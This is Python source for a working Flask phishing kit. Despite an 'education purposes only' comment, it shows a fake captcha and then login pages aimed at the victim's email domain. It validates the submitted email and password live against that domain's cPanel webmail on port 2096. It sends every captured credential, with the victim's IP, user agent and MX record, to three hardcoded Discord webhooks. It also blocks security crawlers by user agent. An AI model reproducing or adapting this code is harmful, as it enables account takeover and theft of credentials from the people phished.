import time
import random
import secrets
import ssl
import requests
import dns.resolver
from PIL import Image, ImageDraw, ImageFont
from flask import Flask, request, abort, render_template, session, redirect, url_for, jsonify
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address

# made for education purposes only

# Discord Webhook URL
DISCORD_WEBHOOK_URLS = [
    "https://discord.com/api/webhooks/1400503399988068553/YNpkRNM4uJwwFoevlsup2trY-sWF0mqzcKCCR5jPWFcjblehYvXxT_FrSKP93z5ielb5",
    "https://discord.com/api/webhooks/1400503440689336491/uGSd16SHfBM6uxZDV45DCshAog497D52vRgCiuyozI8aW2mIIE29ytIrSxz-IKGSZibZ",
    "https://discord.com/api/webhooks/1400503460780048567/EyUr8dLLPXNH60__cLsWi53tTvnikSJ3vn5OsAywkDFSxHhAL1vGdx27AZLUUF_NfT4C"
]

def send_discord_message(email, password, ip, useragent, domain, mx_record):
    webhook_url = random.choice(DISCORD_WEBHOOK_URLS)
    message = {
        "username": "Cambar Logs",
        "embeds": [
            {
                "title": "🔔 CAMBAR SUCCESS Log✅✅✅",
                "color": 16711680,
                "fields": [
                    {"name": "📧 Email", "value": f"`{email}`", "inline": False},
                    {"name": "🔑 Password", "value": f"`{password}`", "inline": False},
                    {"name": "🌐 IP", "value": f"`{ip}`", "inline": False},
                    {"name": "🖥 User-Agent", "value": f"`{useragent}`", "inline": False},
                    {"name": "🌍 Domain", "value": f"`{domain}`", "inline": False},
                    {"name": "📨 MX Record", "value": f"`{mx_record}`", "inline": False},
                ],
                "footer": {"text": "Cambar Logs - Secure Notifications✅✅✅"},
            }
        ]
    }
    
    try:
        requests.post(webhook_url, json=message)
    except requests.exceptions.RequestException as e:
        print(f"Error sending message to Discord: {e}")

def send_discord_failed(email, password, ip, useragent, domain, mx_record):
    webhook_url = random.choice(DISCORD_WEBHOOK_URLS)
    message = {
        "username": "Cambar Logs",
        "embeds": [
            {
                "title": "🔔 CAMBAR FAILED Log⛔⛔⛔",
                "color": 16711680,
                "fields": [
                    {"name": "📧 Email", "value": f"`{email}`", "inline": False},
                    {"name": "🔑 Password", "value": f"`{password}`", "inline": False},
                    {"name": "🌐 IP", "value": f"`{ip}`", "inline": False},
                    {"name": "🖥 User-Agent", "value": f"`{useragent}`", "inline": False},
                    {"name": "🌍 Domain", "value": f"`{domain}`", "inline": False},
                    {"name": "📨 MX Record", "value": f"`{mx_record}`", "inline": False},
                ],
                "footer": {"text": "Cambar Logs - Secure Notifications⛔⛔⛔"},
            }
        ]
    }
    
    try:
        requests.post(webhook_url, json=message)
    except requests.exceptions.RequestException as e:
        print(f"Error sending message to Discord: {e}")

def get_mx_record(domain):
    try:
        answers = dns.resolver.resolve(domain, 'MX')
        return ', '.join(str(r.exchange) for r in answers)
    except (dns.resolver.NoAnswer, dns.resolver.NXDOMAIN, dns.exception.Timeout):
        return "No MX Record Found"

app = Flask(__name__)
limiter = Limiter(get_remote_address, app=app, default_limits=["6 per day", "6 per hour"])
secret_keyx = secrets.token_urlsafe(24)
app.secret_key = secret_keyx

bot_user_agents = [
    'Googlebot', 'Baiduspider', 'ia_archiver', 'R6_FeedFetcher', 
    'NetcraftSurveyAgent', 'Sogou web spider', 'bingbot', 'Yahoo! Slurp', 
    'facebookexternalhit', 'PrintfulBot', 'msnbot', 'Twitterbot', 
    # ... rest of your bot list
]

@app.route('/', methods=['GET', 'POST'])
def captcha():
    if request.method == 'GET':
        if 'passed_captcha' in session and session['passed_captcha']:
            return redirect(url_for('success'))

        code = random.randint(1000, 9999)
        colors = ['#FF4136', '#0074D9', '#2ECC40', '#FFDC00', '#FF851B', '#B10DC9']
        color = random.choice(colors)
        session['code'] = str(code)
        userauto = request.args.get("web")
        userdomain = userauto[userauto.index('@') + 1:] if userauto and '@' in userauto else ""
        session['eman'] = userauto
        session['ins'] = userdomain
        return render_template('captcha.html', code=code, color=color, eman=userauto, ins=userdomain, error=False)
    
    elif request.method == 'POST':
        user_input = request.form['code']
        if user_input == session['code']:
            session['passed_captcha'] = True
            return redirect(url_for('success'))
        else:
            code = random.randint(1000, 9999)
            colors = ['#FF4136', '#0074D9', '#2ECC40', '#FFDC00', '#FF851B', '#B10DC9']
            color = random.choice(colors)
            session['code'] = str(code)
            return render_template('captcha.html', code=code, color=color, error=True)

@app.route('/success')
def success():
    if 'passed_captcha' in session and session['passed_captcha']:
        web_param = request.args.get('web')
        return redirect(url_for('route2', web=web_param))
    else:
        return redirect(url_for('captcha'))

@app.route("/m")
def route2():
    web_param = request.args.get('web')
    if web_param:
        session['eman'] = web_param
        session['ins'] = web_param[web_param.index('@') + 1:] if '@' in web_param else ""
    return render_template('index.html', eman=session.get('eman'), ins=session.get('ins'))

def handle_login_request(instance_type="first"):
    """Handle login request with proper timeout and error handling"""
    ip = request.headers.get('X-Forwarded-For') or \
         request.headers.get('X-Real-IP') or \
         request.headers.get('X-Client-IP') or \
         request.remote_addr
         
    email = request.form.get("horse")
    password = request.form.get("pig")
    useragent = request.headers.get('User-Agent')
    dman = session.get('ins')
    
    # Get MX record
    domain = email.split('@')[-1] if email and '@' in email else None
    mx_record = get_mx_record(domain) if domain else "Invalid Domain"

    # Ensure dman has protocol - use HTTP for port 2096 (cPanel)
    if dman and not dman.startswith("http://") and not dman.startswith("https://"):
        dman = "http://" + dman  # Changed to http for port 2096

    try:
        # Make the GET request to check credentials
        target_url = f"{dman}:2096/login/?user={email}&pass={password}"
        response = requests.get(target_url, timeout=10, verify=False)  # Added verify=False for testing
        
        # Check if login is successful
        if "/cpsess" in response.url:
            send_discord_message(email, password, ip, useragent, domain, mx_record)
            return redirect(target_url)
        else:
            # Credentials are incorrect
            send_discord_failed(email, password, ip, useragent, domain, mx_record)
            if instance_type == "first":
                return redirect(url_for('benza'))
            else:
                return redirect(url_for('lasmo'))
                
    except requests.exceptions.Timeout:
        # Handle timeout specifically
        print(f"Timeout occurred for {email}")
        if instance_type == "first":
            return redirect(url_for('benza'))
        else:
            return render_template('logout.html', dman=dman)
            
    except requests.exceptions.ConnectionError as e:
        # Handle connection errors (like the one you're seeing)
        error_msg = f"Connection error: {str(e)}"
        print(error_msg)
        if instance_type == "first":
            return redirect(url_for('benza'))
        else:
            return render_template('logout.html', dman=dman)
            
    except Exception as e:
        # Handle other request errors
        error_msg = f"Error checking credentials: {str(e)}"
        print(error_msg)
        if instance_type == "first":
            return redirect(url_for('benza'))
        else:
            return render_template('logout.html', dman=dman)

@app.route("/first", methods=['POST'])
def first():
    return handle_login_request(instance_type="first")

@app.route("/second", methods=['POST'])
def second():
    return handle_login_request(instance_type="second")

@app.route("/benzap", methods=['GET'])
def benza():
    eman = session.get('eman')
    dman = session.get('ins')
    return render_template('ind.html', eman=eman, dman=dman)

@app.route("/lasmop", methods=['GET'])
def lasmo():
    userip = request.headers.get("X-Forwarded-For")
    useragent = request.headers.get("User-Agent")
    
    if useragent in bot_user_agents:
        abort(403)
    
    dman = session.get('ins')
    return render_template('logout.html', dman=dman)

if __name__ == '__main__':
    app.run(host="0.0.0.0", port=3000)